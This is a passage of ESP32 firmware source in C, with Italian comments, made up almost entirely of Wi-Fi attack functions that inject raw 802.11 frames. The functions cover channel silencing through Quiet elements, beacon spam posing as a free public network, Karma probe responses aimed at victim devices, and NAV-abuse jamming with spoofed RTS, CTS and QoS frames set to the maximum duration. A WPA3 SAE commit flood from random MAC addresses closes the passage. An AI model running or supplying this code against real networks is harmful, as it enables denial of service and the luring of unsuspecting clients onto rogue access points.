    packet[offset++] = 40; // Tag Number
    packet[offset++] = 6;  // Length
    packet[offset++] = 1;  // Quiet Count (Tra 1 beacon inizia il silenzio)
    packet[offset++] = 1;  // Quiet Period (Ogni beacon)
    packet[offset++] = 0xFF; // Duration (Low Byte) - Max durata
    packet[offset++] = 0xFF; // Duration (High Byte)
    packet[offset++] = 0x00; // Offset (Subito)
    packet[offset++] = 0x00;

    esp_err_t err = esp_wifi_80211_tx(WIFI_IF_STA, packet, offset, false);
    if (err != ESP_OK) {
        wifi_dropped_frame_increment();
    }
    return err;
}


esp_err_t wifi_attack_softap_beacon_spam(const char *ssid, uint8_t channel)
{
    if(ssid == NULL) return ESP_ERR_INVALID_ARG;

    static uint16_t seq_num = 0; // Variabile statica per incrementare la sequenza
    uint8_t mac[6] = { 0 };
    esp_wifi_get_mac(ESP_IF_WIFI_AP, mac);

    uint8_t beacon_frame[256];
    uint16_t offset = 0;

    // --- MAC HEADER (24 Byte) ---
    beacon_frame[offset++] = 0x80; beacon_frame[offset++] = 0x00; // Frame Control (Beacon)
    beacon_frame[offset++] = 0x00; beacon_frame[offset++] = 0x00; // Duration
    memset(&beacon_frame[offset], 0xFF, 6); offset += 6;          // Destination (Broadcast)
    memcpy(&beacon_frame[offset], mac, 6);  offset += 6;          // Source
    memcpy(&beacon_frame[offset], mac, 6);  offset += 6;          // BSSID
    
    // Sequence Control (Incrementale)
    seq_num = (seq_num + 1) % 4096;
    beacon_frame[offset++] = (seq_num << 4) & 0xFF; // Frag number 0
    beacon_frame[offset++] = (seq_num >> 4) & 0xFF;

    // --- FIXED PARAMETERS (12 Byte) ---
    // Timestamp (8 Byte) - Microsecondi reali
    uint64_t ts = esp_timer_get_time();
    memcpy(&beacon_frame[offset], &ts, 8); 
    offset += 8;

    // Beacon Interval (2 Byte) - es. 100 TU (102.4ms)
    beacon_frame[offset++] = 0x64; beacon_frame[offset++] = 0x00;

    // Capability Info (2 Byte) - ESS + Short Preamble
    beacon_frame[offset++] = 0x21; beacon_frame[offset++] = 0x00;

    // --- TAGGED PARAMETERS ---
    
    // 1. SSID
    beacon_frame[offset++] = 0x00; // Tag Number
    beacon_frame[offset++] = strlen(ssid);
    memcpy(&beacon_frame[offset], ssid, strlen(ssid));
    offset += strlen(ssid);

    // 2. Supported Rates
    uint8_t rates[] = {0x82, 0x84, 0x8B, 0x96, 0x0C, 0x12, 0x18, 0x24};
    beacon_frame[offset++] = 0x01;
    beacon_frame[offset++] = sizeof(rates);
    memcpy(&beacon_frame[offset], rates, sizeof(rates));
    offset += sizeof(rates);

    // 3. DS Parameter (Channel)
    beacon_frame[offset++] = 0x03;
    beacon_frame[offset++] = 0x01;
    beacon_frame[offset++] = channel;

    // 4. TIM (Traffic Indication Map) - FONDAMENTALE per i client moderni
    // Tag 5, Len 4, DTIM Count 0, DTIM Period 1, Bitmap Control 0, Bitmap 0
    uint8_t tim[] = {0x00, 0x01, 0x00, 0x00}; 
    beacon_frame[offset++] = 0x05; // Tag TIM
    beacon_frame[offset++] = sizeof(tim);
    memcpy(&beacon_frame[offset], tim, sizeof(tim));
    offset += sizeof(tim);

    // 5. ERP Information (Opzionale ma utile per 802.11g/n)
    beacon_frame[offset++] = 0x2A;
    beacon_frame[offset++] = 0x01;
    beacon_frame[offset++] = 0x00;

    // 6. Interworking (802.11u) - Suggerisce che è una rete pubblica gratuita
    beacon_frame[offset++] = 0x6B; // Tag 107 (Interworking)
    beacon_frame[offset++] = 0x05; // Length
    beacon_frame[offset++] = 0x0F; // Access Network Type: Free public network (0x00) + Internet (0x0F)
    // Venue Info (Unspecified)
    beacon_frame[offset++] = 0x00; 
    beacon_frame[offset++] = 0x00; 
    beacon_frame[offset++] = 0x00; 
    beacon_frame[offset++] = 0x00;

    esp_err_t err = esp_wifi_80211_tx(WIFI_IF_STA, beacon_frame, offset, false);
    if (err != ESP_OK) {
        wifi_dropped_frame_increment();
    }
    return err;
}


esp_err_t wifi_attack_send_karma_probe_response(const uint8_t *victim_mac, const char *requested_ssid, uint8_t channel)
{
    uint8_t my_mac[6];
    esp_wifi_get_mac(WIFI_IF_AP, my_mac);

    struct libwifi_probe_resp probe_resp_logic = {0};
    int ret_create = libwifi_create_probe_resp(&probe_resp_logic, victim_mac, my_mac, my_mac, requested_ssid, channel);

    if (ret_create != 0) {
        ESP_LOGE("KARMA", "Errore creazione struct probe response");
        libwifi_free_probe_resp(&probe_resp_logic);
        return ESP_FAIL;
    }

    uint8_t buffer[256];
    size_t frame_len = libwifi_dump_probe_resp(&probe_resp_logic, buffer, sizeof(buffer));
    if (frame_len == 0) {
        ESP_LOGE("KARMA", "Errore dump probe response");
        libwifi_free_probe_resp(&probe_resp_logic);
        return ESP_FAIL;
    }
    
    /* Spam */
    esp_err_t err = ESP_OK;
    for (uint8_t i = 0; i < 5; i++) 
    {
        err = esp_wifi_80211_tx(WIFI_IF_AP, buffer, frame_len, false);
        if (err != ESP_OK) {
            wifi_dropped_frame_increment();
        }
    }

    libwifi_free_probe_resp(&probe_resp_logic);
    return ESP_OK;
}


esp_err_t wifi_attack_nav_abuse_rts(const uint8_t bssid[6])
{
    if (bssid == NULL) return ESP_ERR_INVALID_ARG;

    // Frame RTS (Request to Send) - Type Control (0x1), Subtype RTS (0xB) -> 0xB4
    // Duration: 32767 microsecondi (0x7FFF) - Il massimo valore per bloccare il canale
    uint8_t rts_packet[20] = {
        0xB4, 0x00,                         // Frame Control (RTS)
        0xFF, 0x7F,                         // Duration (High value ~32ms)
        0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, // Receiver Address (Broadcast o Target)
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // Transmitter Address (Spoofed BSSID)
        // No Sequence control in Control Frames usually, but ESP32 API handles padding
    };

    memcpy(&rts_packet[4], bssid, 6);   // Receiver: Target AP (lo costringiamo a leggere)
    memcpy(&rts_packet[10], bssid, 6);  // Transmitter: Target AP (sembra che sia LUI a chiedere silenzio)

    esp_err_t err = esp_wifi_80211_tx(WIFI_IF_STA, rts_packet, 16, false); 
    if (err != ESP_OK) {
        wifi_dropped_frame_increment();
    }
    return err;
}


esp_err_t wifi_attack_nav_abuse_cts(const uint8_t bssid[6])
{
    if (bssid == NULL) return ESP_ERR_INVALID_ARG;
    // CTS Frame (10 bytes + FCS calcolato dal driver)
    // Structure: FC (2) + Duration (2) + RA (6)
    uint8_t cts_packet[10] = {
        /* Frame Control: CTS (0xC4) */
        0xC4, 0x00, 
        /* Duration: MAX (32ms) */
        0xFF, 0x7F, 
        /* Receiver Address (RA) */
        // Qui si mette il BSSID dell'AP o Broadcast ff:ff:ff:ff:ff:ff
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00 
    };

    memcpy(&cts_packet[4], bssid, 6); 

    esp_err_t err = esp_wifi_80211_tx(WIFI_IF_STA, cts_packet, sizeof(cts_packet), false);
    if (err != ESP_OK) {
        wifi_dropped_frame_increment();
    }
    return err;
}


esp_err_t wifi_attack_nav_abuse_qos_null(const uint8_t target[6], const uint8_t bssid[6])
{
    if (target == NULL || bssid == NULL) return ESP_ERR_INVALID_ARG;

    static uint16_t seq = 0;
    // Frame QoS Null (Type: Data, Subtype: QoS Null)
    // Should bypass hardware check because its a data frame not control frame
    uint8_t qos_null_packet[26] = {
        /* Frame Control: Type Data (0x02), Subtype QoS Null (0x0C) -> 0xC8 */
        // Nota: 0xC8 = 1100 1000 (Subtype 12, Type 2, Version 0)
        0xC8, 0x01, // ToDS=1 (fingiamo di inviare all'AP)
        /* DURATION: attack payload*/
        0xFF, 0x7F, // ~32ms (Max NAV)
        /* Address 1: BSSID (Receiver - L'AP) */
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        /* Address 2: Source (Il Target o Random) */
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        /* Address 3: Destination (L'AP o Target) */
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        /* Sequence Control */
        0x00, 0x00,
        /* QoS Control (2 Bytes) - Necessario per frame QoS */
        0x00, 0x00 
    };

    seq++;
    qos_null_packet[22] = (seq & 0x0F);       // Fragment number (sempre 0)
    qos_null_packet[23] = (seq >> 4) & 0xFF;

    memcpy(&qos_null_packet[4], bssid, 6);   // A1: A chi lo mandiamo (AP)
    memcpy(&qos_null_packet[10], target, 6); // A2: Chi siamo (Target vittima o Random)
    memcpy(&qos_null_packet[16], bssid, 6);  // A3: BSSID

    esp_err_t err = esp_wifi_80211_tx(WIFI_IF_STA, qos_null_packet, sizeof(qos_null_packet), false);
    if (err != ESP_OK) {
        wifi_dropped_frame_increment();
    }
    return err;
}


esp_err_t wifi_attack_nav_abuse_qos_data(const uint8_t target[6], const uint8_t bssid[6])
{
    if (target == NULL || bssid == NULL) return ESP_ERR_INVALID_ARG;

    static uint16_t sequence_counter = 0; 
    // Usiamo QoS DATA (0x88)
    // 26 byte header + 1 byte payload = 27 byte
    uint8_t qos_data_packet[27] = { 
        /* Frame Control: QoS Data (0x88) */
        0x88, 
        0x01, // ToDS=1 (Verso l'AP)
        /* DURATION: MAX NAV */
        0xFF, 0x7F, // 32ms
        /* Address 1: BSSID (AP) */
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        /* Address 2: Source (Target) */
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        /* Address 3: Destination (AP) */
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        /* Sequence Control (Placeholder, viene sovrascritto sotto) */
        0x00, 0x00,
        /* QoS Control */
        0x00, 0x00, // Normal Ack Policy
        /* PAYLOAD FINTO (1 Byte) */
        0xAA // Junk
    };

    memcpy(&qos_data_packet[4], bssid, 6);   // A1: AP (Receiver)
    memcpy(&qos_data_packet[10], target, 6); // A2: Target (Source/Transmitter)
    memcpy(&qos_data_packet[16], bssid, 6);  // A3: AP (Destination)

    sequence_counter++;
    if (sequence_counter > 4095) sequence_counter = 0; // Max 12 bit (4095)

    uint16_t seq_field = (sequence_counter << 4);

    qos_data_packet[22] = seq_field & 0xFF;
    qos_data_packet[23] = (seq_field >> 8) & 0xFF;

    esp_err_t err = esp_wifi_80211_tx(WIFI_IF_STA, qos_data_packet, sizeof(qos_data_packet), false);
    if (err != ESP_OK) {
        wifi_dropped_frame_increment();
    }
    return err;
}


esp_err_t wifi_attack_nav_abuse_qos_data_broadcast(const uint8_t ap_bssid[6])
{
    if (ap_bssid == NULL) return ESP_ERR_INVALID_ARG;

    static uint16_t seq_num = 0;
    uint8_t packet[27] = {
        // Frame Control: QoS Data (0x88) + FromDS (0x02) = 0x8A
        0x88, 0x02, 
        // DURATION: 32ms (IL PAYLOAD DELL'ATTACCO)
        // L'hardware NON lo toccherà perché Address 1 è Broadcast!
        0xFF, 0x7F, 
        // Address 1: Receiver (BROADCAST) -> Target di tutti i client
        0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
        // Address 2: Transmitter (BSSID AP) -> Chi sta parlando
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        // Address 3: Source (BSSID AP) -> Origine dati
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        // Sequence Control (Gestito manualmente)
        0x00, 0x00,
        // QoS Control
        0x00, 0x00,
        // Dummy Payload (1 Byte)
        0xAA 
    };

    memcpy(&packet[10], ap_bssid, 6); // A2
    memcpy(&packet[16], ap_bssid, 6); // A3

    seq_num++;
    if (seq_num > 4095) seq_num = 0;
    
    uint16_t seq_field = (seq_num << 4);
    packet[22] = seq_field & 0xFF;
    packet[23] = (seq_field >> 8) & 0xFF;

    esp_err_t err = esp_wifi_80211_tx(WIFI_IF_STA, packet, sizeof(packet), false);
    if (err != ESP_OK) {
        wifi_dropped_frame_increment();
    }
    return err;
}


esp_err_t wifi_attack_wpa3_sae_flood(const uint8_t bssid[6])
{
    if (bssid == NULL) return ESP_ERR_INVALID_ARG;

    // Buffer aumentato per contenere il payload completo
    uint8_t sae_commit_packet[150]; 
    
    // Genera MAC Random (Src)
    uint8_t rand_mac[6];
    esp_fill_random(rand_mac, 6);
    rand_mac[0] &= 0xFE; rand_mac[0] |= 0x02; // Unicast locale random

    // 1. Header 802.11 Authentication (24 Byte)
    uint8_t header[] = {
        0xB0, 0x00,                         // FC: Auth
        0x3A, 0x01,                         // Duration
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // Dest (BSSID - sarà sovrascritto)
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // Source (Random - sarà sovrascritto)
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // BSSID (sarà sovrascritto)
        0x00, 0x00                          // Seq
    };

    // 2. Auth Body: SAE (Algo=3), Seq=1 (Commit), Status=0 (6 Byte)
    uint8_t auth_body[] = {
        0x03, 0x00, // Auth Algorithm: SAE (3)
        0x01, 0x00, // Auth Sequence: 1 (Commit)
        0x00, 0x00  // Status Code: Success
    };

    // 3. SAE Parameters
    uint8_t group_id[] = {0x13, 0x00}; // Group 19 (NIST P-256) - Little Endian

    // 4. SAE Data (Scalar + Element)
    // Per P-256: Scalar (32B) + Element X (32B) + Element Y (32B) = 96 Byte
    uint8_t sae_payload[96]; 
    esp_fill_random(sae_payload, sizeof(sae_payload));

    // --- Assemblaggio ---
    int offset = 0;

    // Copia Header e indirizzi
    memcpy(sae_commit_packet, header, sizeof(header));
    memcpy(&sae_commit_packet[4], bssid, 6);     // Dest
    memcpy(&sae_commit_packet[10], rand_mac, 6); // Src
    memcpy(&sae_commit_packet[16], bssid, 6);    // BSSID
    offset += sizeof(header);

    // Copia Auth Body
    memcpy(&sae_commit_packet[offset], auth_body, sizeof(auth_body));
    offset += sizeof(auth_body);

    // Copia Group ID
    memcpy(&sae_commit_packet[offset], group_id, 2);
    offset += 2;

    // Copia Payload Random (Scalar + Element)
    memcpy(&sae_commit_packet[offset], sae_payload, sizeof(sae_payload));
    offset += sizeof(sae_payload);

    // Invio (Usa la tecnica burst/no-delay discussa prima per saturare)
    esp_err_t err = esp_wifi_80211_tx(WIFI_IF_STA, sae_commit_packet, offset, false);
    if (err != ESP_OK) {
        wifi_dropped_frame_increment();
    }
    return err;
}